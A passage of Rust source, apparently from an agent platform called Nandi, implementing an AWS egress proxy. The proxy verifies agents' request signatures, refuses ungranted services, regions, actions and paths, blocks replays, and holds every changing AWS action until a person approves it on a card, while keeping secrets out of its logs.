        return Asked::NoRun;
    };
    let (status, by) = approvals::ask_status(
        &state,
        &summary,
        approvals::AWS_CALL_PREFIX,
        AWS_CALL_TOOL,
        card,
        CARD_WAIT,
    )
    .await;
    match status {
        ApprovalStatus::Approved => {
            log::info!(
                "AWS call in run {} approved by {}",
                run.id,
                by.unwrap_or_default()
            );
            Asked::Approved
        }
        ApprovalStatus::Rejected => Asked::Declined,
        _ => Asked::Expired,
    }
}

pub(super) fn router(context: ProxyContext, state: &AppState) -> Router {
    let egress: Arc<EgressState> = state.egress().clone();
    let (finder, asker) = (state.clone(), state.clone());
    let find_run: FindRunFn = Arc::new(move |agent| Box::pin(current_run(finder.clone(), agent)));
    let ask: AskFn = Arc::new(move |run, card| Box::pin(ask_in_run(asker.clone(), run, card)));
    let session: SessionFn = Arc::new(move |agent, identity, policy| {
        let egress = egress.clone();
        Box::pin(async move {
            egress
                .credentials()
                .session(&agent, &identity, &policy, PROXY_SESSION_SECS)
                .await
        })
    });
    let endpoint: EndpointFn = Arc::new(aws_endpoint);
    let log: LogFn =
        Arc::new(|entry: EgressLogEntry| -> BoxFuture<'static, ()> { Box::pin(record(entry)) });
    router_with(ProxyState {
        context,
        session,
        endpoint,
        log,
        client: upstream_client(),
        find_run,
        ask,
        gate: Arc::default(),
        hold: HOLD,
    })
}

/// Tests beyond this module (the sandbox suite): the endpoint with
/// `egress`'s sessions, every call sent on to `upstream`, nothing logged,
/// and no run to ask in, so changing calls are refused
#[cfg(test)]
pub(super) fn router_to(
    context: ProxyContext,
    egress: Arc<EgressState>,
    upstream: String,
) -> Router {
    let session: SessionFn = Arc::new(move |agent, identity, policy| {
        let egress = egress.clone();
        Box::pin(async move {
            egress
                .credentials()
                .session(&agent, &identity, &policy, PROXY_SESSION_SECS)
                .await
        })
    });
    let endpoint: EndpointFn = Arc::new(move |_: &AwsService, _: &str| upstream.clone());
    let log: LogFn = Arc::new(|_| Box::pin(async {}));
    let find_run: FindRunFn = Arc::new(|_| Box::pin(async { None }));
    let ask: AskFn = Arc::new(|_, _| Box::pin(async { Asked::NoRun }));
    router_with(ProxyState {
        context,
        session,
        endpoint,
        log,
        client: upstream_client(),
        find_run,
        ask,
        gate: Arc::default(),
        hold: HOLD,
    })
}

fn router_with(state: ProxyState) -> Router {
    Router::new()
        .route(ROUTE, any(handle))
        .route(&format!("{ROUTE}/"), any(handle))
        .route(&format!("{ROUTE}/{{*rest}}"), any(handle))
        .layer(DefaultBodyLimit::max(MAX_REQUEST_BYTES))
        .with_state(state)
}

fn upstream_client() -> reqwest::Client {
    reqwest::Client::builder()
        // A redirect would carry the session's signature somewhere else
        .redirect(reqwest::redirect::Policy::none())
        // The host's own proxy settings must not apply (or loop back here)
        .no_proxy()
        .timeout(UPSTREAM_TIMEOUT)
        .connect_timeout(Duration::from_secs(10))
        .build()
        .unwrap_or_default()
}

/// One call's log entry, filled in as the call is understood
struct Call<'a> {
    log: &'a LogFn,
    agent: String,
    /// `ec2:DescribeInstances us-east-1`: never a query, body or key
    target: String,
    protocol: Protocol,
    started: Instant,
}

impl Call<'_> {
    async fn record(&self, allowed: bool, status: StatusCode, error: Option<String>) {
        (self.log)(EgressLogEntry {
            ts: crate::db::ts(crate::db::now_ms()),
            agent_id: self.agent.clone(),
            kind: EgressKind::Aws,
            target: self.target.clone(),
            allowed,
            status: Some(status.as_u16()),
            duration_ms: Some(self.started.elapsed().as_secs_f64() * 1000.0),
            error,
        })
        .await;
    }

    /// Refused by Nandi's rules
    async fn refuse(&self, status: StatusCode, code: &str, message: &str) -> Response {
        self.record(false, status, Some(message.to_string())).await;
        aws_error(self.protocol, status, code, message)
    }

    /// Allowed, but it couldn't be made
    async fn fail(&self, status: StatusCode, code: &str, message: &str) -> Response {
        self.record(true, status, Some(message.to_string())).await;
        aws_error(self.protocol, status, code, message)
    }
}

async fn handle(State(state): State<ProxyState>, request: Request) -> Response {
    let (parts, body) = request.into_parts();
    let mut call = Call {
        log: &state.log,
        agent: "unknown".to_string(),
        target: "aws".to_string(),
        protocol: Protocol::guess(&parts.headers),
        started: Instant::now(),
    };
    // Who: the placeholder key names the agent's token, which signed it.
    // Checked before the body is read.
    let Some(auth) = parts
        .headers
        .get(header::AUTHORIZATION)
        .and_then(|value| value.to_str().ok())
        .and_then(parse_authorization)
    else {
        return call
            .refuse(
                StatusCode::FORBIDDEN,
                "MissingAuthenticationToken",
                "The request is not signed with AWS Signature V4 in its headers",
            )
            .await;
    };
    let Some((token, agent)) = state
        .context
        .tokens
        .token_where(|token| placeholder_access_key_id(token) == auth.key_id)
    else {
        return call
            .refuse(
                StatusCode::FORBIDDEN,
                "InvalidClientTokenId",
                "Unknown access key: use the AWS keys Nandi set in this container",
            )
            .await;
    };
    if super::build_registries::is_build_identity(&agent) {
        return call
            .refuse(
                StatusCode::FORBIDDEN,
                "AccessDenied",
                super::build_registries::REFUSED,
            )
            .await;
    }
    call.agent = agent;
    if let Err(why) = check_headers(&parts.headers, &auth.signed_headers) {
        return call
            .refuse(StatusCode::BAD_REQUEST, "InvalidRequest", why)
            .await;
    }
    let Ok(body) = to_bytes(body, MAX_REQUEST_BYTES).await else {
        return call
            .refuse(
                StatusCode::PAYLOAD_TOO_LARGE,
                "RequestEntityTooLarge",
                "The request body is too large",
            )
            .await;
    };
    // A changing request that ran is refused if replayed (`ChangeGate`)
    if let Err(why) = verify_signature(
        &parts.method,
        &parts.uri,
        &parts.headers,
        &body,
        &auth,
        &token,
        SystemTime::now(),
    ) {
        return call
            .refuse(StatusCode::FORBIDDEN, "SignatureDoesNotMatch", why)
            .await;
    }

    // Where: a service Nandi knows, in a region the agent may use
    if REFUSED_SERVICES.contains(&auth.service.as_str()) {
        call.target = log_name(&auth.service);
        let message = format!("Agents can't call AWS {} through Nandi", call.target);
        return call
            .refuse(StatusCode::FORBIDDEN, "AccessDenied", &message)
            .await;
    }
    let Some(service) = find_service(&auth.service) else {
        call.target = format!("{} (unknown service)", log_name(&auth.service));
        let message = format!(
            "AWS service '{}' isn't available through Nandi",
            log_name(&auth.service)
        );
        return call
            .refuse(StatusCode::FORBIDDEN, "AccessDenied", &message)
            .await;
    };
    call.protocol = service.protocol;
    call.target = service.iam_name.to_string();
    if !is_region(&auth.region) {
        return call
            .refuse(
                StatusCode::FORBIDDEN,
                "AccessDenied",
                "The signature's scope names no valid AWS region",
            )
            .await;
    }
    let region = auth.region.as_str();
    call.target = format!("{} {region}", service.iam_name);
    let capabilities = match (state.context.capabilities)(&call.agent) {
        Ok(capabilities) => capabilities,
        Err(e) => return call.refuse(StatusCode::FORBIDDEN, "AccessDenied", &e).await,
    };
    let Some(aws) = capabilities.aws.as_ref() else {
        return call
            .refuse(
                StatusCode::FORBIDDEN,
                "AccessDenied",
                "This agent has no AWS capabilities",
            )
            .await;
    };
    if !service.global && !aws.regions.is_empty() && !aws.regions.iter().any(|r| r == region) {
        let message = format!("This agent may not call AWS in {region}");
        return call
            .refuse(StatusCode::FORBIDDEN, "AccessDenied", &message)
            .await;
    }

    // What: the action, granted and only reading
    let rest = parts
        .uri
        .path()
        .strip_prefix(ROUTE)
        .filter(|rest| !rest.is_empty())
        .unwrap_or("/");
    if !safe_path(rest) {
        return call
            .refuse(
                StatusCode::BAD_REQUEST,
                "InvalidRequest",
                "The request path isn't allowed",
            )
            .await;
    }
    let query = parts.uri.query();
    let scope = ArnScope::new(aws.role.as_deref(), region);
    let request = ApiRequest {
        method: &parts.method,
        rest,
        query,
        headers: &parts.headers,
        body: &body,
    };
    let api = match api_call(service, &request, &scope) {
        Ok(api) => api,
        Err(e) => {
            return call
                .refuse(StatusCode::BAD_REQUEST, "InvalidAction", &e)
                .await
        }
    };
    let shown = api.shown();
    call.target = match &shown {
        None => format!("{}:{} {region}", service.iam_name, api.action),
        Some(resource) => format!(
            "{}:{} {region} {}",
            service.iam_name,
            api.action,
            log_text(resource, MAX_LOGGED_RESOURCE)
        ),
    };
    if !granted(&capabilities, service.iam_name, &api) {
        let message = format!(
            "{}:{} is not granted by this agent's aws capabilities",
            service.iam_name, api.action
        );
        return call
            .refuse(StatusCode::FORBIDDEN, "AccessDenied", &message)
            .await;
    }
    let Some(policy) = capabilities.session_policy() else {
        return call
            .refuse(
                StatusCode::FORBIDDEN,
                "AccessDenied",
                "This agent grants no AWS actions",
            )
            .await;
    };

    // A changing action: once, with the person's approval
    if aws_action_kind(service.iam_name, &api.action) == AwsActionKind::Change {
        if state.gate.replayed(&auth.key_id, &auth.signature) {
            return call
                .refuse(StatusCode::FORBIDDEN, "AccessDenied", REPLAYED)
                .await;
        }
        let Some(run) = (state.find_run)(call.agent.clone()).await else {
            return call
                .refuse(StatusCode::FORBIDDEN, "AccessDenied", NEEDS_A_RUN)
                .await;
        };
        let named = format!("{}:{}", service.iam_name, api.action);
        let amz = amz_headers(&auth.signed_headers, &parts.headers);
        let fingerprint = fingerprint(
            &parts.method,
            &parts.uri,
            &body,
            &CallParts {
                service: service.iam_name,
                region,
                action: &api.action,
                agent: &call.agent,
                run: &run.id,
                amz: &amz,
            },
        );
        let topic = format!("{}\n{}\n{named}", run.id, call.agent);
        // What will change, for the person only: the egress log keeps none
        // of it
        let shown_headers: serde_json::Map<String, Value> = amz
            .iter()
            .map(|(name, value)| {
                let value = if secret_name(name) {
                    HIDDEN.to_string()
                } else {
                    log_text(value, MAX_LOGGED_RESOURCE)
                };
                (name.clone(), json!(value))
            })
            .collect();
        // Nothing cut silently: each cut is counted on the card
        let (param_rows, more_rows) = card_param_rows(service.protocol, query, &body);
        let (full_request, full_cut) =
            card_full_request(service.protocol, &parts.method, rest, query, &body);
        let mut card = json!({
            "title": format!("Run AWS {named} in {region}"),
            "agent": call.agent,
            "service": service.iam_name,
            "action": api.action,
            "region": region,
            "params": card_params(service.protocol, query, &body),
            "paramRows": param_rows,
            "fullRequest": full_request,
            "headers": shown_headers,
            "run": run.id,
            "unattended": run.unattended,
        });
        if let Some(resource) = &shown {
            card["resource"] = json!(log_text(resource, MAX_LOGGED_RESOURCE));
        }
        let named_resources = api.named();
        if named_resources.len() > 1 {
            card["resources"] = json!(named_resources
                .iter()
                .take(MAX_CARD_RESOURCES)
                .map(|r| log_text(r, MAX_LOGGED_RESOURCE))
                .collect::<Vec<_>>());
            if named_resources.len() > MAX_CARD_RESOURCES {
                card["moreResources"] = json!(named_resources.len() - MAX_CARD_RESOURCES);
            }
        }
        if more_rows > 0 {
            card["moreParamRows"] = json!(more_rows);
        }
        if full_cut > 0 {
            card["fullRequestCutChars"] = json!(full_cut);
        }
        if !run.others.is_empty() {
            card["otherRuns"] = json!(run.others);
        }
        let ask = state.ask.clone();
        let change = Change {
            fingerprint: &fingerprint,
            topic: &topic,
        };
        let verdict = state
            .gate
            .decide(change, move || ask(run, card), state.hold)
            .await;
        match verdict {
            Verdict::Run => state.gate.ran_now(&auth.key_id, &auth.signature),
            Verdict::Hold => {
                let message = format!(
                    "Waiting for the person to approve {named} in Nandi. Retry the same call."
                );
                call.record(
                    false,
                    StatusCode::SERVICE_UNAVAILABLE,
                    Some("waiting for approval".to_string()),
                )
                .await;
                return aws_error(
                    call.protocol,
                    StatusCode::SERVICE_UNAVAILABLE,
                    "SlowDown",
                    &message,
                );
            }
            Verdict::NoRun => {
                return call
                    .refuse(StatusCode::FORBIDDEN, "AccessDenied", NEEDS_A_RUN)
                    .await
            }
            Verdict::Declined => {
                let message =
                    format!("The person didn't approve {named}. Don't try it again in this task.");
                return call
                    .refuse(StatusCode::FORBIDDEN, "AccessDenied", &message)
                    .await;
            }
            Verdict::Expired => {
                let message =
                    format!("Nobody answered the approval card for {named}, so it didn't run.");
                return call
                    .refuse(StatusCode::FORBIDDEN, "AccessDenied", &message)
                    .await;
            }
        }
    }

    // As whom: the agent's scoped session
    let identity = AwsIdentity {
        profile: aws.profile.clone(),
        role: aws.role.clone(),
    };
    let session = match (state.session)(call.agent.clone(), identity, policy).await {
        Ok(session) => session,
        Err(e) if e.contains(EXPIRED_MESSAGE) => {
            return call
                .fail(StatusCode::FORBIDDEN, "ExpiredToken", EXPIRED_MESSAGE)
                .await
        }
        Err(e) if e.contains(NEEDS_ROLE_MESSAGE) => {
            return call
                .fail(StatusCode::FORBIDDEN, "AccessDenied", NEEDS_ROLE_MESSAGE)
                .await
        }
        Err(e) => {
            // AWS's words name roles and accounts: the host's log only
            log::warn!("No AWS session for agent '{}': {e}", call.agent);
            return call
                .fail(StatusCode::FORBIDDEN, "AccessDenied", SESSION_FAILED)
                .await;
        }
    };

    // Signed again and sent to the endpoint from the table
    let s3 = service.signing_name == "s3";
    let url = format!(
        "{}{rest}{}",
        (state.endpoint)(service, region),
        query.map(|q| format!("?{q}")).unwrap_or_default()
    );
    let forwarded = forwarded_headers(&auth.signed_headers, &parts.headers);
    let keys = SignInKeys {
        access_key: session.credentials.access_key.clone(),
        secret_key: session.credentials.secret_key.clone(),
        session_token: Some(session.credentials.session_token.clone()),
        expires_at: Some(session.credentials.expires_at),
        region: region.to_string(),
    };
    let signature = match sign_with(
        &keys,
        service.signing_name,
        region,
        parts.method.as_str(),
        &url,
        &forwarded,
        &body,
        SystemTime::now(),
        upstream_settings(s3),
    ) {
        Ok(signature) => signature,
        Err(e) => {
            return call
                .fail(StatusCode::BAD_GATEWAY, "InternalFailure", &e)
                .await
        }
    };
    let mut outgoing = state
        .client
        .request(parts.method.clone(), url.as_str())
        .body(body);
    for (name, value) in forwarded
        .iter()
        .copied()
        .chain(signature.iter().map(|(n, v)| (n.as_str(), v.as_str())))
    {
        outgoing = outgoing.header(name, value);
    }
    let answer = match outgoing.send().await {
        Ok(answer) => answer,
        Err(e) => {
            // Without the URL: its query is the agent's
            let message = e.without_url().to_string();
            return call
                .fail(StatusCode::BAD_GATEWAY, "ServiceUnavailable", &message)
                .await;
        }
    };
    let status = answer.status();
    let headers = answer.headers().clone();
    if status.is_client_error() {
        // AWS's own text names roles and accounts: only its error code
        // reaches the agent and the egress log
        let bytes = answer.bytes().await.unwrap_or_default();
        let code = aws_error_code(&headers, &bytes).unwrap_or_else(|| {
            log_name(
                &status
                    .canonical_reason()
                    .unwrap_or("ClientError")
                    .replace(' ', ""),
            )
        });
        log::info!(
            "AWS refused {} for agent '{}' ({status}): {}",
            call.target,
            call.agent,
            String::from_utf8_lossy(&bytes)
                .chars()
                .take(1000)
                .collect::<String>()
        );
        if EXPIRED_CODES.contains(&code.as_str()) {
            return call
                .fail(StatusCode::FORBIDDEN, "ExpiredToken", EXPIRED_MESSAGE)
                .await;
        }
        let message = format!("AWS refused this call ({code})");
        call.record(true, status, Some(message.clone())).await;
        return aws_error(call.protocol, status, &code, &message);
    }
    call.record(true, status, None).await;
    relay(
        call.protocol,
        status,
        &headers,
        Body::from_stream(answer.bytes_stream()),
    )
}

/// The upstream's answer, streamed as it arrives
fn relay(protocol: Protocol, status: StatusCode, headers: &HeaderMap, body: Body) -> Response {
    let mut response = Response::builder().status(status);
    for (name, value) in headers {
        if !HOP_HEADERS.contains(&name.as_str()) {
            response = response.header(name, value);
        }
    }
    response.body(body).unwrap_or_else(|_| {
        aws_error(
            protocol,
            StatusCode::BAD_GATEWAY,
            "InternalFailure",
            "unreadable upstream answer",
        )
    })
}

/// AWS error codes that mean the session's keys are expired or unknown:
/// the person logs in again
const EXPIRED_CODES: [&str; 3] = [
    "ExpiredToken",
    "ExpiredTokenException",
    "InvalidClientTokenId",
];

/// The error code in an AWS error answer (header, XML `<Code>` or JSON
/// `__type`), cleaned; never its message
fn aws_error_code(headers: &HeaderMap, body: &[u8]) -> Option<String> {
    let from_header = headers
        .get("x-amzn-errortype")
        .and_then(|v| v.to_str().ok())
        .map(|v| v.split(':').next().unwrap_or_default().to_string());
    let text = String::from_utf8_lossy(body);
    let from_xml = text
        .split_once("<Code>")
        .and_then(|(_, rest)| rest.split_once("</Code>"))
        .map(|(code, _)| code.to_string());
    let from_json = serde_json::from_slice::<serde_json::Value>(body)
        .ok()
        .and_then(|v| {
            v.get("__type")
                .or_else(|| v.get("code"))
                .and_then(|c| c.as_str())
                .map(|c| c.rsplit('#').next().unwrap_or_default().to_string())
        });
    from_header
        .or(from_xml)
        .or(from_json)
        .map(|code| log_name(&code))
        .filter(|code| !code.is_empty())
}

/// Headers whose second value could steer the check one way and AWS the
/// other
const SINGLE_HEADERS: [&str; 6] = [
    "host",
    "authorization",
    "content-type",
    "x-amz-date",
    "x-amz-target",
    "x-amz-content-sha256",
];

/// Headers that steer which action runs: present only if signed
const STEERING_HEADERS: [&str; 2] = ["content-type", "x-amz-target"];

/// Refuses requests whose headers could mean one call to the check and
/// another to AWS
fn check_headers(headers: &HeaderMap, signed: &[String]) -> Result<(), &'static str> {
    if SINGLE_HEADERS
        .iter()
        .any(|name| headers.get_all(*name).iter().count() > 1)
    {
        return Err("The request repeats a header that must appear once");
    }
    if STEERING_HEADERS
        .iter()
        .any(|name| headers.contains_key(*name) && !signed.iter().any(|s| s == name))
    {
        return Err("Content-Type and X-Amz-Target must be signed");
    }
    Ok(())
}

/// An inbound `Authorization: AWS4-HMAC-SHA256 ...` header.
#[derive(Debug, Clone, PartialEq, Eq)]
struct InboundAuth {
    key_id: String,
    /// `YYYYMMDD` from the credential scope
    date: String,
    region: String,
    service: String,
    /// Lowercase, as the client listed them
    signed_headers: Vec<String>,
    signature: String,
}

fn parse_authorization(value: &str) -> Option<InboundAuth> {
    let fields = value.strip_prefix("AWS4-HMAC-SHA256 ")?;
    let (mut credential, mut signed, mut signature) = (None, None, None);
    for field in fields.split(',') {
        let (name, value) = field.trim().split_once('=')?;
        match name {
            "Credential" => credential = Some(value),
            "SignedHeaders" => signed = Some(value),
            "Signature" => signature = Some(value),
            _ => return None,
        }
    }
    let scope: Vec<&str> = credential?.split('/').collect();
    let [key_id, date, region, service, "aws4_request"] = scope.as_slice() else {
        return None;
    };
    let signature = signature?;
    if signature.len() != 64 || !signature.chars().all(|c| c.is_ascii_hexdigit()) {
        return None;
    }
    let signed_headers: Vec<String> = signed?.split(';').map(str::to_string).collect();
    if signed_headers
        .iter()
        .any(|h| h.is_empty() || h.chars().any(|c| c.is_ascii_uppercase()))
    {
        return None;
    }
    Some(InboundAuth {
        key_id: key_id.to_string(),
        date: date.to_string(),
        region: region.to_string(),
        service: service.to_string(),
        signed_headers,
        signature: signature.to_ascii_lowercase(),
    })
}

/// Checks the client's SigV4 signature with `secret` (the agent's proxy
/// token): the request came from that agent, unchanged.
#[allow(clippy::too_many_arguments)]
fn verify_signature(
    method: &Method,
    uri: &Uri,
    headers: &HeaderMap,
    body: &[u8],
    auth: &InboundAuth,
    secret: &str,
    now: SystemTime,
) -> Result<(), &'static str> {
    let date = headers
        .get("x-amz-date")
        .and_then(|v| v.to_str().ok())
        .ok_or("The request has no X-Amz-Date")?;
    let time = parse_amz_date(date).ok_or("X-Amz-Date is not a date")?;
    if auth.date.len() != 8 || !date.starts_with(&auth.date) {
        return Err("The signature's scope date doesn't match X-Amz-Date");
    }
    let skew = match now.duration_since(time) {
        Ok(skew) => skew,
        Err(e) => e.duration(),
    };
    if skew > MAX_CLOCK_SKEW {
        return Err("The request time is too far from now (check the container's clock)");
    }
    for required in ["host", "x-amz-date"] {
        if !auth.signed_headers.iter().any(|h| h == required) {
            return Err("The signature must cover the host and x-amz-date headers");
        }
    }
    if let Some(hash) = headers.get("x-amz-content-sha256") {
        if hash.as_bytes() != sha256_hex(body).as_bytes() {
            return Err("The payload hash doesn't match the body (unsigned and streaming payloads aren't supported)");
        }
    }
    let mut signed: Vec<(&str, &str)> = Vec::new();
    for name in auth.signed_headers.iter().filter(|h| *h != "x-amz-date") {
        let mut found = false;
        for value in headers.get_all(name.as_str()) {
            let value = value.to_str().map_err(|_| "A signed header isn't text")?;
            signed.push((name.as_str(), value));
            found = true;
        }
        if !found {
            return Err("A signed header is missing from the request");
        }
    }
    let path = uri.path_and_query().map_or("/", |p| p.as_str());
    let url = format!("http://nandi-egress{path}");
    let keys = SignInKeys {
        access_key: auth.key_id.clone(),
        secret_key: secret.to_string(),
        session_token: None,
        expires_at: None,
        region: auth.region.clone(),
    };
    let expected = signature_with(
        &keys,
        &auth.service,
        &auth.region,
        method.as_str(),
        &url,
        &signed,
        body,
        time,
        client_settings(auth.service == "s3"),
    )
    .map_err(|_| "The request can't be checked")?;
    if constant_time_eq(expected.as_bytes(), auth.signature.as_bytes()) {
        Ok(())
    } else {
        Err("The signature doesn't match (the secret key must be this agent's proxy token)")
    }
}

/// How a client signed: every header it listed, S3 paths as sent
fn client_settings(s3: bool) -> SigningSettings {
    let mut settings = SigningSettings::default();
    settings.excluded_headers = None;
    if s3 {
        settings.percent_encoding_mode = PercentEncodingMode::Single;
        settings.uri_path_normalization_mode = UriPathNormalizationMode::Disabled;
    }
    settings
}

/// How Nandi signs the call to AWS (S3 wants its payload hash header)
fn upstream_settings(s3: bool) -> SigningSettings {
    let mut settings = SigningSettings::default();
    if s3 {
        settings.percent_encoding_mode = PercentEncodingMode::Single;
        settings.uri_path_normalization_mode = UriPathNormalizationMode::Disabled;
        settings.payload_checksum_kind = PayloadChecksumKind::XAmzSha256;
    }
    settings
}

/// `20231114T221320Z`
fn parse_amz_date(value: &str) -> Option<SystemTime> {
    let time = chrono::NaiveDateTime::parse_from_str(value, "%Y%m%dT%H%M%SZ")
        .ok()?
        .and_utc();
    let secs = u64::try_from(time.timestamp()).ok()?;
    Some(SystemTime::UNIX_EPOCH + Duration::from_secs(secs))
}

fn constant_time_eq(a: &[u8], b: &[u8]) -> bool {
    a.len() == b.len() && a.iter().zip(b).fold(0u8, |acc, (x, y)| acc | (x ^ y)) == 0
}

/// The client's signed headers that go on to AWS (so only verified ones do)
fn forwarded_headers<'a>(signed: &'a [String], headers: &'a HeaderMap) -> Vec<(&'a str, &'a str)> {
    signed
        .iter()
        .filter(|name| !NOT_FORWARDED.contains(&name.as_str()))
        .flat_map(|name| {
            headers
                .get_all(name.as_str())
                .into_iter()
                .filter_map(move |value| value.to_str().ok().map(|value| (name.as_str(), value)))
        })
        .collect()
}

/// A path that means the same to the grant check and to AWS: no `.` or
/// `..` segments (encoded or not) and no backslashes
fn safe_path(rest: &str) -> bool {
    rest.starts_with('/')
        && percent_decode(rest).is_some_and(|decoded| {
            !decoded.contains('\\') && !decoded.split('/').any(|seg| seg == "." || seg == "..")
        })
}

fn percent_decode(text: &str) -> Option<String> {
    let bytes = text.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' {
            let hex = text.get(i + 1..i + 3)?;
            if !hex.chars().all(|c| c.is_ascii_hexdigit()) {
                return None;
            }
            out.push(u8::from_str_radix(hex, 16).ok()?);
            i += 3;
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }
    String::from_utf8(out).ok()
}

/// What the agent's name for a service (or AWS's error code) looks like
/// in the log
fn log_name(text: &str) -> String {
    text.chars()
        .filter(|c| c.is_ascii_alphanumeric() || *c == '-')
        .take(64)
        .collect()
}

/// Agent-chosen text (an S3 key) as the log shows it: no control
/// characters, at most `max` characters
fn log_text(text: &str, max: usize) -> String {
    text.chars().filter(|c| !c.is_control()).take(max).collect()
}

/// The API call a request makes, and the resources it names as ARNs.
/// None named, or [`UNKNOWN_RESOURCE`]: only grants without resources
/// match it.
#[derive(Debug, Clone, PartialEq, Eq)]
struct ApiCall {
    action: String,
    resources: Vec<String>,
}

impl ApiCall {
    /// The resources Nandi could name
    fn named(&self) -> Vec<&str> {
        self.resources
            .iter()
            .map(String::as_str)
            .filter(|r| *r != UNKNOWN_RESOURCE)
            .collect()
    }

    /// The resource for the log and the card: the first, and how many more
    fn shown(&self) -> Option<String> {
        let named = self.named();
        let first = named.first()?;
        Some(match named.len() {
            1 => (*first).to_string(),
            n => format!("{first} (+{} more)", n - 1),
        })
    }
}

/// The parts of a request the action and resources are read from
struct ApiRequest<'a> {
    method: &'a Method,
    /// The path after [`ROUTE`]
    rest: &'a str,
    query: Option<&'a str>,
    headers: &'a HeaderMap,
    body: &'a [u8],
}

/// What a resource's ARN is built from: the partition and account of the
/// agent's role (calls run in the role's account), and the call's region.
/// Without a role the account isn't known: names that aren't ARNs stay
/// [`UNKNOWN_RESOURCE`].
struct ArnScope<'a> {
    partition: String,
    region: &'a str,
    account: Option<String>,
}

impl<'a> ArnScope<'a> {
    fn new(role: Option<&str>, region: &'a str) -> Self {
        let parts: Vec<&str> = role
            .filter(|role| role.starts_with("arn:"))
            .map(|role| role.split(':').collect())
            .unwrap_or_default();
        let account = parts
            .get(4)
            .filter(|a| a.len() == 12 && a.chars().all(|c| c.is_ascii_digit()))
            .map(|a| (*a).to_string());
        let partition = match parts.get(1) {
            Some(partition) if !partition.is_empty() => (*partition).to_string(),
            _ => partition_of(region).to_string(),
        };
        Self {
            partition,
            region,
            account,
        }
    }

    /// `value` as an ARN: an ARN as it is, a name `kind` allows as
    /// `prefix{name}` in the role's account and the call's region
    fn arn(&self, service: &str, prefix: &str, value: Option<&str>, kind: NameKind) -> String {
        let Some(value) = value.filter(|v| !v.is_empty() && v.len() <= 2048) else {
            return UNKNOWN_RESOURCE.to_string();
        };
        if value.starts_with("arn:") {
            return if value.chars().all(arn_char) {
                value.to_string()
            } else {
                UNKNOWN_RESOURCE.to_string()
            };
        }
        match &self.account {
            Some(account) if kind.allows(value) => format!(
                "arn:{}:{service}:{}:{account}:{prefix}{value}",
                self.partition, self.region
            ),
            _ => UNKNOWN_RESOURCE.to_string(),
        }
    }
}

fn partition_of(region: &str) -> &'static str {
    if region.starts_with("cn-") {
        "aws-cn"
    } else if region.starts_with("us-gov-") {
        "aws-us-gov"
    } else {
        "aws"
    }
}

fn arn_char(c: char) -> bool {
    c.is_ascii_alphanumeric()
        || matches!(c, '-' | '_' | '.' | '/' | '#' | ':' | '+' | '=' | ',' | '@')
}

/// The IAM action that also names an API action in grants (grants may use
/// either)
fn iam_alias(service: &str, action: &str) -> Option<&'static str> {
    match (service, action) {
        ("s3", "ListObjects" | "ListObjectsV2" | "HeadBucket") => Some("ListBucket"),
        ("s3", "ListBuckets") => Some("ListAllMyBuckets"),
        // IAM has no s3:HeadObject: GetObject authorizes it
        ("s3", "HeadObject") => Some("GetObject"),
        _ => None,
    }
}

/// The agent's grants allow `api`: its action on every resource it names
fn granted(capabilities: &Capabilities, service: &str, api: &ApiCall) -> bool {
    let unknown = [UNKNOWN_RESOURCE.to_string()];
    let resources: &[String] = if api.resources.is_empty() {
        &unknown
    } else {
        &api.resources
    };
    std::iter::once(api.action.as_str())
        .chain(iam_alias(service, &api.action))
        .any(|action| {
            resources
                .iter()
                .all(|resource| capabilities.allows_aws(service, action, resource))
        })
}

fn api_call(
    service: &AwsService,
    request: &ApiRequest<'_>,
    scope: &ArnScope<'_>,
) -> Result<ApiCall, String> {
    match service.protocol {
        Protocol::Json | Protocol::Query | Protocol::Ec2 => {
            let action = rpc_action(
                service.protocol,
                request.rest,
                request.query,
                request.headers,
                request.body,
            )?;
            let resources = rpc_resources(service, request, scope)?;
            Ok(ApiCall { action, resources })
        }
        Protocol::RestJson => rest_json_call(service.signing_name, request, scope),
        Protocol::RestXml => s3_call(
            request.method,
            request.rest,
            request.query,
            request.headers,
            scope,
        ),
    }
}

/// The resources an RPC call names: EC2's `InstanceId` / `InstanceId.N`,
/// Logs' log groups. Other services name none Nandi reads.
fn rpc_resources(
    service: &AwsService,
    request: &ApiRequest<'_>,
    scope: &ArnScope<'_>,
) -> Result<Vec<String>, String> {
    match service.signing_name {
        "ec2" => {
            let mut pairs = form_pairs(request.query.unwrap_or_default());
            if !request.body.is_empty() {
                let body =
                    std::str::from_utf8(request.body).map_err(|_| "The form body isn't text")?;
                pairs.extend(form_pairs(body));
            }
            Ok(ec2_resources(&pairs, scope))
        }
        "logs" => Ok(json_resources("logs", request.body, scope)),
        _ => Ok(Vec::new()),
    }
}

/// The resources an EC2 form names under [`EC2_RESOURCE_PARAMS`] (`Name`
/// or `Name.N`, in any case, from the query and the body alike). Any other
/// parameter that names a resource (`ImageId`, `Ebs.SnapshotId`, ...) makes
/// the call's resource unknown.
fn ec2_resources(pairs: &[(String, String)], scope: &ArnScope<'_>) -> Vec<String> {
    let mut resources = Vec::new();
    for (name, value) in pairs {
        let lower = name.to_ascii_lowercase();
        // `InstanceId.1` → `instanceid`; `BlockDeviceMapping.1.Ebs.SnapshotId`
        // → its last named part, `snapshotid`
        let segments: Vec<&str> = lower
            .split('.')
            .filter(|s| !s.chars().all(|c| c.is_ascii_digit()))
            .collect();
        let checked = match segments.as_slice() {
            [single] => EC2_RESOURCE_PARAMS.iter().find(|(key, _)| key == single),
            _ => None,
        };
        match checked {
            Some((_, prefix)) => {
                resources.push(scope.arn("ec2", prefix, Some(value.as_str()), NameKind::Plain))
            }
            None if segments.last().is_some_and(|last| resource_like(last)) => {
                resources.push(UNKNOWN_RESOURCE.to_string())
            }
            None => {}
        }
    }
    resources
}

/// The values a JSON field names: a string, or a list of them. Anything
/// else (a number, null, an empty list, an object) names an unknown one.
fn json_names(value: &Value) -> Vec<Option<&str>> {
    match value {
        Value::Array(items) if !items.is_empty() => items.iter().map(Value::as_str).collect(),
        value => vec![value.as_str()],
    }
}

/// The resources a JSON body names under [`JSON_RESOURCE_KEYS`] and
/// [`NESTED_RESOURCE_KEYS`]. Any other field that names a resource (by its
/// name, or an ARN at any depth), and a body Nandi can't read as one
/// object (CBOR, a key named twice), make the call's resource unknown, so
/// grants with resources refuse it.
fn json_resources(service: &str, body: &[u8], scope: &ArnScope<'_>) -> Vec<String> {
    let unknown = || UNKNOWN_RESOURCE.to_string();
    let Some(object) = json_object(body) else {
        return vec![unknown()];
    };
    let mut resources = Vec::new();
